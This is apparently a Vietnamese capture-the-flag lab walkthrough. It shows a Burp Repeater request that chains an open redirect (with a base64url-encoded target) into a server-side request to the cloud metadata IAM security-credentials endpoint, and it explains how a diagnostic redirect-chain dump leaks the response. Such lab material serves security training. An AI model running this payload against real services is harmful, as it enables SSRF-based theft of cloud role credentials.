# CP5 - Leak Role Discovery Flag Bang Burp Suite

## Muc Tieu

Dung diagnostic state de leak response body cua metadata role list.

Target:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Response body mong doi:

```text
FLAG{imds_role_discovery_via_redirect_state}
```

## Target Da Chuan Bi

Base64url cua metadata role list:

```text
aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8
```

Dung `stopAt=7` de redirect chain di qua status khong dinh nghia truoc khi toi metadata.

## Thuc Hien Tren Burp

Dan request sau vao Repeater va bam Send:

```http
GET /auth/callback?return_url=http%3A%2F%2Fredirect-server%3A5000%2Fredir%3Fto%3DaHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8%26stopAt%3D7 HTTP/1.1
Host: localhost:5003
Connection: close

```

## Ket Qua Mong Doi

Response la diagnostic report va chain cuoi cung co body:

```text
FLAG{imds_role_discovery_via_redirect_state}
```

Trong Burp, dung Search trong response de tim:

```text
FLAG{
imds_role_discovery_via_redirect_state
```

## Y Nghia

CP5 chung minh leak khong phai do metadata endpoint loi. Metadata chi tra role name/role id binh thuong. Leak xay ra vi victim dump full redirect chain sau khi da roi vao error state.
